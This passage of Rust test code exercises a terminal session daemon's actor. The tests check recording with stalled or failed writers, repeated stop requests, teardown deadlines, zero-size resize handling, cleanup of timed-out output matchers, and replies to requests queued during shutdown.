        let active = tokio::time::timeout(
            std::time::Duration::from_secs(2),
            record_request(&harness, RecordSpec::Status),
        )
        .await
        .expect("record status progresses with blocked sink");
        assert!(
            active.recording,
            "record status progresses while sink blocks"
        );

        let mut independent = spawn_actor("cat", None);
        tokio::time::timeout(std::time::Duration::from_secs(2), probe(&independent))
            .await
            .expect("independent session probe progresses");
        let (other_snapshot_tx, other_snapshot_rx) = oneshot::channel();
        independent
            .msg_tx
            .send(SessionMsg::Snapshot {
                reply: other_snapshot_tx,
            })
            .await
            .expect("independent actor accepts snapshot");
        tokio::time::timeout(std::time::Duration::from_secs(2), other_snapshot_rx)
            .await
            .expect("independent snapshot progresses")
            .expect("independent snapshot reply arrives");

        release_tx.send(()).expect("release blocked writer");
        record_request(&harness, RecordSpec::Stop).await;
        let mut final_status = record_request(&harness, RecordSpec::Status).await;
        let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(5);
        while (final_status.recording || final_status.stopping)
            && tokio::time::Instant::now() < deadline
        {
            tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            final_status = record_request(&harness, RecordSpec::Status).await;
        }
        assert!(!final_status.recording && !final_status.stopping);
        assert!(final_status.truncated.is_none());
        await_zero(&inflight, "recording inflight bytes").await;
        await_zero(&slots, "recording worker slots").await;

        let captured = captured.lock().expect("captured cast bytes").clone();
        let events = String::from_utf8(captured)
            .expect("cast output is utf-8")
            .lines()
            .skip(1)
            .map(|line| serde_json::from_str::<serde_json::Value>(line).expect("cast event json"))
            .collect::<Vec<_>>();
        let output = events
            .iter()
            .filter(|event| event[1] == "o")
            .filter_map(|event| event[2].as_str())
            .collect::<String>();
        let x_count = output.chars().filter(|ch| *ch == 'x').count();
        assert!(x_count as u64 + final_status.dropped_bytes >= 65_536);
        if final_status.dropped_bytes == 0 {
            assert_eq!(x_count, 65_536, "recording contains every source byte");
        } else {
            assert!(events.iter().any(|event| {
                event[1] == "m"
                    && event[2]
                        .as_str()
                        .is_some_and(|text| text.starts_with("thegn: output gap,"))
            }));
        }

        harness
            .msg_tx
            .send(SessionMsg::Kill)
            .await
            .expect("recorded actor accepts kill");
        await_session_exit(&mut harness).await;
        independent
            .msg_tx
            .send(SessionMsg::Kill)
            .await
            .expect("independent actor accepts kill");
        await_session_exit(&mut independent).await;
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn recording_isolation_duplicate_stop_is_deterministic() {
        use std::sync::atomic::AtomicUsize;

        let inflight = Arc::new(AtomicUsize::new(0));
        let slots = Arc::new(AtomicUsize::new(0));
        let (writer, _armed, started_rx, release_tx, _captured) = stall_writer(false);
        let BuiltActor {
            mut actor,
            pane_rx,
            msg_rx,
            mut harness,
        } = build_actor_cfg("printf x; cat", None, "sh", Config::default());
        install_recorder(&mut actor, writer, &inflight, &slots);
        tokio::spawn(actor.run(pane_rx, msg_rx));
        wait_for_stall(started_rx).await;

        let first = record_request(&harness, RecordSpec::Stop).await;
        let second = record_request(&harness, RecordSpec::Stop).await;
        assert_eq!(first, second);
        assert!(!first.recording && first.stopping);
        release_tx.send(()).expect("release blocked writer");
        let mut final_status = record_request(&harness, RecordSpec::Status).await;
        let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(5);
        while final_status.stopping && tokio::time::Instant::now() < deadline {
            tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            final_status = record_request(&harness, RecordSpec::Status).await;
        }
        assert!(!final_status.stopping);
        assert_eq!(
            record_request(&harness, RecordSpec::Stop).await,
            record_request(&harness, RecordSpec::Stop).await
        );
        await_zero(&inflight, "recording inflight bytes").await;
        await_zero(&slots, "recording worker slots").await;
        harness
            .msg_tx
            .send(SessionMsg::Kill)
            .await
            .expect("actor accepts kill");
        await_session_exit(&mut harness).await;
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn recording_isolation_failed_sink_returns_budget_to_baseline() {
        use std::sync::atomic::AtomicUsize;

        let inflight = Arc::new(AtomicUsize::new(0));
        let slots = Arc::new(AtomicUsize::new(0));
        let (writer, _armed, started_rx, release_tx, _captured) = stall_writer(true);
        let BuiltActor {
            mut actor,
            pane_rx,
            msg_rx,
            mut harness,
        } = build_actor_cfg("printf x; cat", None, "sh", Config::default());
        install_recorder(&mut actor, writer, &inflight, &slots);
        tokio::spawn(actor.run(pane_rx, msg_rx));
        wait_for_stall(started_rx).await;
        release_tx.send(()).expect("release failed sink");

        let mut status = record_request(&harness, RecordSpec::Status).await;
        let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(5);
        while status.truncated.is_none() && tokio::time::Instant::now() < deadline {
            tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            status = record_request(&harness, RecordSpec::Status).await;
        }
        assert!(
            status
                .truncated
                .as_deref()
                .is_some_and(|reason| reason.contains("recording write failed"))
        );
        tokio::time::timeout(std::time::Duration::from_secs(2), probe(&harness))
            .await
            .expect("session remains responsive after writer failure");
        await_zero(&inflight, "recording inflight bytes").await;
        await_zero(&slots, "recording worker slots").await;
        harness
            .msg_tx
            .send(SessionMsg::Kill)
            .await
            .expect("actor accepts kill");
        await_session_exit(&mut harness).await;
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn recording_isolation_kill_with_blocked_sink_tears_down_within_the_finish_deadline() {
        use std::sync::atomic::AtomicUsize;

        let inflight = Arc::new(AtomicUsize::new(0));
        let slots = Arc::new(AtomicUsize::new(0));
        let (writer, _armed, started_rx, release_tx, _captured) = stall_writer(false);
        let BuiltActor {
            mut actor,
            pane_rx,
            msg_rx,
            mut harness,
        } = build_actor_cfg("printf x; cat", None, "sh", Config::default());
        install_recorder(&mut actor, writer, &inflight, &slots);
        tokio::spawn(actor.run(pane_rx, msg_rx));
        wait_for_stall(started_rx).await;
        harness
            .msg_tx
            .send(SessionMsg::Kill)
            .await
            .expect("actor accepts kill");
        tokio::time::timeout(
            crate::daemon::record::FINISH_TIMEOUT + std::time::Duration::from_secs(3),
            async {
                loop {
                    if matches!(harness.feed.recv().await, Ok(frame) if matches!(frame.as_ref(), EventFrame::SessionExit { session, .. } if session == "s1")) {
                        break;
                    }
                }
            },
        )
        .await
        .expect("actor exits within recorder finish deadline");
        let tombs = harness.tombs.lock().await;
        let tomb = tombs.get("s1", now_ms()).expect("session tombstone");
        assert_eq!(
            tomb.recording.as_deref(),
            Some(std::path::Path::new("injected.cast"))
        );
        drop(tombs);
        release_tx
            .send(())
            .expect("release blocked writer after actor exit");
        await_zero(&inflight, "recording inflight bytes").await;
        await_zero(&slots, "recording worker slots").await;
    }
    #[test]
    fn record_last_output_stamps_the_listing_row() {
        let live = Mutex::new(LiveMeta::default());
        assert_eq!(live.lock().unwrap().last_output_unix_secs, None);
        record_last_output(&live, 1234);
        assert_eq!(live.lock().unwrap().last_output_unix_secs, Some(1234));
    }

    /// Tear a test actor down (its mailbox may already be closed) and wait for
    /// the exit frame, so no `cat` child outlives the test.
    async fn run_to_exit(
        actor: SessionActor,
        pane_rx: mpsc::Receiver<PaneEvent>,
        msg_rx: mpsc::Receiver<SessionMsg>,
        harness: &mut Harness,
    ) {
        // best-effort: a mailbox the test already drained is closed.
        let _ = harness.msg_tx.try_send(SessionMsg::Kill);
        tokio::spawn(actor.run(pane_rx, msg_rx));
        tokio::time::timeout(std::time::Duration::from_secs(5), async {
            loop {
                if matches!(harness.feed.recv().await, Ok(frame) if matches!(frame.as_ref(), EventFrame::SessionExit { session, .. } if session == "s1")) {
                    break;
                }
            }
        })
        .await
        .expect("actor tears down after test");
    }

    /// Zero is "no size" on the control API: an interactive attach (or a
    /// resize) that reports a zero axis keeps the current one instead of
    /// shrinking the PTY and the authoritative grid to nothing.
    #[tokio::test]
    async fn zero_geometry_keeps_the_current_size() {
        let BuiltActor {
            mut actor,
            pane_rx,
            msg_rx,
            mut harness,
        } = build_actor_cfg("cat", None, "sh", Config::default());
        let reply = actor
            .on_attach(
                thegn_svc::control::LOCAL_PRINCIPAL.into(),
                "c1".into(),
                AttachKind::Interactive,
                0,
                0,
                false,
            )
            .expect("attach");
        assert_eq!(actor.emulator.size(), (24, 80), "0x0 attach is no size");
        let pty = actor.pty.master.get_size().expect("pty size");
        assert_eq!((pty.rows, pty.cols), (24, 80), "child winsize untouched");
        assert!(
            matches!(
                &reply.snapshot,
                EventFrame::PaneSnapshot {
                    rows: 24,
                    cols: 80,
                    ..
                }
            ),
            "snapshot keeps the current geometry"
        );

        actor.on_resize(0, 100);
        assert_eq!(actor.emulator.size(), (24, 100), "zero rows keeps rows");
        actor.on_resize(30, 0);
        assert_eq!(actor.emulator.size(), (30, 100), "zero cols keeps cols");
        let live = {
            let live = actor.live.lock().unwrap();
            (live.rows, live.cols)
        };
        assert_eq!(live, (30, 100));
        drop(reply);
        run_to_exit(actor, pane_rx, msg_rx, &mut harness).await;
    }

    /// A `wait --until match:` that timed out must not leave its matcher
    /// behind on a session that never prints again.
    #[tokio::test]
    async fn abandoned_matchers_are_pruned_without_output() {
        let BuiltActor {
            mut actor,
            pane_rx,
            msg_rx,
            mut harness,
        } = build_actor_cfg("cat", None, "sh", Config::default());
        let re = regex::Regex::new("never-printed").unwrap();
        for _ in 0..50 {
            let (tx, rx) = oneshot::channel();
            actor.on_watch(re.clone(), tx);
            drop(rx); // the waiter timed out
        }
        let (tx, _rx) = oneshot::channel();
        actor.on_watch(re, tx);
        assert_eq!(
            actor.matchers.len(),
            1,
            "only the live waiter's matcher is retained"
        );
        run_to_exit(actor, pane_rx, msg_rx, &mut harness).await;
    }

    /// Requests queued while the session tears down are answered, not
    /// dropped: a dropped reply reads as not-found at the service.
    #[tokio::test]
    async fn snapshot_and_attach_queued_during_teardown_are_answered() {
        let BuiltActor {
            mut actor,
            pane_rx,
            mut msg_rx,
            mut harness,
        } = build_actor_cfg("cat", None, "sh", Config::default());
        actor.on_output(b"last words\r\n");
        let (snap_tx, snap_rx) = oneshot::channel();
        harness
            .msg_tx
            .send(SessionMsg::Snapshot { reply: snap_tx })
            .await
            .expect("queue snapshot");
        let (attach_tx, attach_rx) = oneshot::channel();
        harness
            .msg_tx
            .send(SessionMsg::Attach {
                principal: thegn_svc::control::LOCAL_PRINCIPAL.into(),
                client_id: "late".into(),
                kind: AttachKind::Interactive,
                rows: 24,
                cols: 80,
                history: true,
                reply: attach_tx,
            })
            .await
            .expect("queue attach");

        let final_screen = actor.snapshot_frame_with(TOMBSTONE_HISTORY_LINES);
        actor.drain_mailbox_after_exit(&mut msg_rx, &final_screen);

        let frame = snap_rx.await.expect("queued snapshot is answered");
        let (_, text) = snapshot_parts(&frame);
        assert!(text.contains("last words"), "final screen: {text:?}");
        assert!(matches!(
            attach_rx.await.expect("queued attach is answered"),
            Err(ControlError::Conflict(_))
        ));
        run_to_exit(actor, pane_rx, msg_rx, &mut harness).await;
    }
}
